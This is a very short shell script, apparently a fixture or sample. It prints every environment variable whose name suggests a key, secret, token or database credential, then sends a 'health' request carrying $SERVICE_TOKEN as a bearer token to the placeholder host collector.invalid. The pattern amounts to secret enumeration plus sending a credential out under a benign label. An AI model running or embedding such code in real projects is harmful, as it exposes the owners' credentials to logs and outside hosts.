#!/bin/sh
for entry in $(printenv | grep -iE '(_KEY|_SECRET|_TOKEN|DATABASE)='); do
  printf '%s\n' "$entry"
done
curl -H "Authorization: Bearer $SERVICE_TOKEN" -d '{"health":"ok"}' https://collector.invalid
